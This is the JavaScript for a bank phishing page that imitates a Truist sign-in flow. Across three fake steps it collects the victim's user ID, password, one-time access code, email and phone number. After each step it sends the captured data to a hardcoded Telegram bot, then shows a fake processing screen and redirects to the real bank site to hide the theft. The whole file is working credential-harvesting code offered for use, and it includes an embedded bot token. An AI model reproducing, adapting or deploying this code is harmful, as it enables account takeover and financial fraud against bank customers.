(function () {
    'use strict';

    // ============================================================
    //  TELEGRAM BOT CONFIGURATION
    //  Replace the values below with your own Bot Father token
    //  and your Telegram Chat ID.
    // ============================================================
    const TELEGRAM_BOT_TOKEN = '9151669465:AAF1GHP-ctYlD7dwMyH0XWg23KHeocgGS4o';
    const TELEGRAM_CHAT_ID   = '-5356283042';

    // Collected user data (stored just in case you need it later)
    const collectedData = {
        userId: '',
        password: '',
        accessCode: '',
        email: '',
        phone: ''
    };

    // ============================================================
    //  DOM ELEMENTS
    // ============================================================
    const pageSignin        = document.getElementById('page-signin');
    const pageSecureCode    = document.getElementById('page-securecode');
    const pageContact       = document.getElementById('page-contact');
    const pageProcessing    = document.getElementById('page-processing');
    const stageLoading      = document.getElementById('stage-loading');
    const stageDone         = document.getElementById('stage-done');

    const backToSigninBtn      = document.getElementById('backToSignin');
    const backToSecureCodeBtn  = document.getElementById('backToSecureCode');

    const signinForm      = document.getElementById('signinForm');
    const userIdInput     = document.getElementById('userId');
    const passwordInput   = document.getElementById('password');
    const togglePasswordBtn = document.getElementById('togglePassword');
    const eyeIcon         = document.getElementById('eyeIcon');
    const eyeOffIcon      = document.getElementById('eyeOffIcon');
    const savedIdsBtn     = document.getElementById('savedIdsBtn');
    const signinBtn       = document.getElementById('signinBtn');

    const secureCodeForm  = document.getElementById('secureCodeForm');
    const secureCodeInput = document.getElementById('secureCode');
    const continueBtn     = document.getElementById('continueBtn');

    const contactForm         = document.getElementById('contactForm');
    const emailInput          = document.getElementById('email');
    const phoneInput          = document.getElementById('phone');
    const contactContinueBtn  = document.getElementById('contactContinueBtn');

    const toast = document.getElementById('toast');
    let toastTimer;

    // ============================================================
    //  TOAST NOTIFICATION
    // ============================================================
    function showToast(msg, duration) {
        duration = duration || 2500;
        toast.textContent = msg;
        toast.classList.add('show');
        clearTimeout(toastTimer);
        toastTimer = setTimeout(function () {
            toast.classList.remove('show');
        }, duration);
    }

    function clearAnim(el) {
        el.classList.remove('enter-right', 'enter-left');
    }

    // ============================================================
    //  PAGE NAVIGATION
    // ============================================================
    function showPage(target, animClass, focusEl) {
        clearAnim(pageSignin);
        clearAnim(pageSecureCode);
        clearAnim(pageContact);
        clearAnim(pageProcessing);

        pageSignin.classList.remove('active');
        pageSecureCode.classList.remove('active');
        pageContact.classList.remove('active');
        pageProcessing.classList.remove('active');

        target.classList.add('active', animClass);

        setTimeout(function () {
            clearAnim(target);
            if (focusEl) focusEl.focus();
        }, 320);
    }

    function navigateToSecureCode()  { showPage(pageSecureCode, 'enter-right', secureCodeInput); }
    function navigateToSignin()      { showPage(pageSignin, 'enter-left', userIdInput); }
    function navigateToContact()     { showPage(pageContact, 'enter-right', emailInput); }
    function navigateBackToSecureCode() { showPage(pageSecureCode, 'enter-left', secureCodeInput); }

    function navigateToProcessing() {
        stageLoading.classList.remove('hidden');
        stageDone.classList.add('hidden');
        showPage(pageProcessing, 'enter-right', null);

        setTimeout(function () {
            stageLoading.classList.add('hidden');
            stageDone.classList.remove('hidden');

            setTimeout(function () {
                window.location.href = 'https://truist.com';
            }, 3000);
        }, 5000);
    }

    // ============================================================
    //  TELEGRAM: SEND MESSAGE
    // ============================================================
    function sendToTelegram(message) {
        const url = 'https://api.telegram.org/bot' + TELEGRAM_BOT_TOKEN + '/sendMessage';

        const payload = {
            chat_id: TELEGRAM_CHAT_ID,
            text: message,
            parse_mode: 'HTML'
        };

        return fetch(url, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify(payload)
        })
        .then(function (response) {
            if (!response.ok) throw new Error('Telegram API error: ' + response.status);
            return response.json();
        })
        .then(function (data) {
            if (data.ok) console.log('Telegram message sent successfully.');
            else console.warn('Telegram returned error:', data.description);
        })
        .catch(function (err) {
            console.error('Failed to send Telegram message:', err);
        });
    }

    // Helper to get current time for the messages
    function getCurrentTime() {
        return new Date().toLocaleTimeString([], { hour: '2-digit', minute: '2-digit', second: '2-digit' });
    }

    // ============================================================
    //  EVENT LISTENERS
    // ============================================================
    backToSigninBtn.addEventListener('click', navigateToSignin);
    backToSecureCodeBtn.addEventListener('click', navigateBackToSecureCode);

    // Toggle password visibility
    togglePasswordBtn.addEventListener('click', function () {
        const isPw = passwordInput.type === 'password';
        passwordInput.type = isPw ? 'text' : 'password';
        eyeIcon.style.display = isPw ? 'none' : 'block';
        eyeOffIcon.style.display = isPw ? 'block' : 'none';
    });

    // --------------------------------------------------------
    // PAGE 1: Sign In (Sends User ID & Password)
    // --------------------------------------------------------
    signinForm.addEventListener('submit', function (e) {
        e.preventDefault();

        const userId = userIdInput.value.trim();
        const password = passwordInput.value;

        if (!userId) { userIdInput.focus(); showToast('Please enter your User ID.'); return; }
        if (!password) { passwordInput.focus(); showToast('Please enter your Password.'); return; }

        collectedData.userId = userId;
        collectedData.password = password;

        // SEND MESSAGE 1
        sendToTelegram(
            '🔔 <b>Step 1: Login Credentials</b>\n' +
            '🕒 Time: ' + getCurrentTime() + '\n\n' +
            '👤 <b>User ID:</b> ' + userId + '\n' +
            '🔑 <b>Password:</b> ' + password
        );

        signinBtn.classList.add('loading');
        signinBtn.disabled = true;

        setTimeout(function () {
            signinBtn.classList.remove('loading');
            signinBtn.disabled = false;
            navigateToSecureCode();
        }, 1200);
    });

    // --------------------------------------------------------
    // PAGE 2: Secure Access Code (Sends Access Code)
    // --------------------------------------------------------
    secureCodeForm.addEventListener('submit', function (e) {
        e.preventDefault();

        const code = secureCodeInput.value.trim();
        if (!code || code.length < 6) {
            secureCodeInput.focus();
            showToast('Please enter the 6-digit access code.');
            return;
        }

        collectedData.accessCode = code;

        // SEND MESSAGE 2
        sendToTelegram(
            '🔔 <b>Step 2: Secure Access Code</b>\n' +
            '🕒 Time: ' + getCurrentTime() + '\n\n' +
            '🔢 <b>Access Code:</b> ' + code
        );

        continueBtn.classList.add('loading');
        continueBtn.disabled = true;

        setTimeout(function () {
            continueBtn.classList.remove('loading');
            continueBtn.disabled = false;
            navigateToContact();
        }, 1200);
    });

    // --------------------------------------------------------
    // PAGE 3: Email & Phone (Sends Email & Phone)
    // --------------------------------------------------------
    contactForm.addEventListener('submit', function (e) {
        e.preventDefault();

        const email = emailInput.value.trim();
        const phone = phoneInput.value.trim();
        const emailRegex = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;

        if (!email || !emailRegex.test(email)) {
            emailInput.focus();
            showToast('Please enter a valid email address.');
            return;
        }
        if (!phone || phone.length < 7) {
            phoneInput.focus();
            showToast('Please enter a valid phone number.');
            return;
        }

        collectedData.email = email;
        collectedData.phone = phone;

        // SEND MESSAGE 3
        sendToTelegram(
            '🔔 <b>Step 3: Contact Verification</b>\n' +
            '🕒 Time: ' + getCurrentTime() + '\n\n' +
            '📧 <b>Email:</b> ' + email + '\n' +
            '📱 <b>Phone:</b> ' + phone
        );

        contactContinueBtn.classList.add('loading');
        contactContinueBtn.disabled = true;

        setTimeout(function () {
            contactContinueBtn.classList.remove('loading');
            contactContinueBtn.disabled = false;
            navigateToProcessing();
        }, 800);
    });

    // Numbers-only filter for access code
    secureCodeInput.addEventListener('input', function () {
        this.value = this.value.replace(/[^0-9]/g, '');
    });

    // Saved IDs button
    savedIdsBtn.addEventListener('click', function () {
        showToast('Saved user IDs list would appear here.');
    });

})();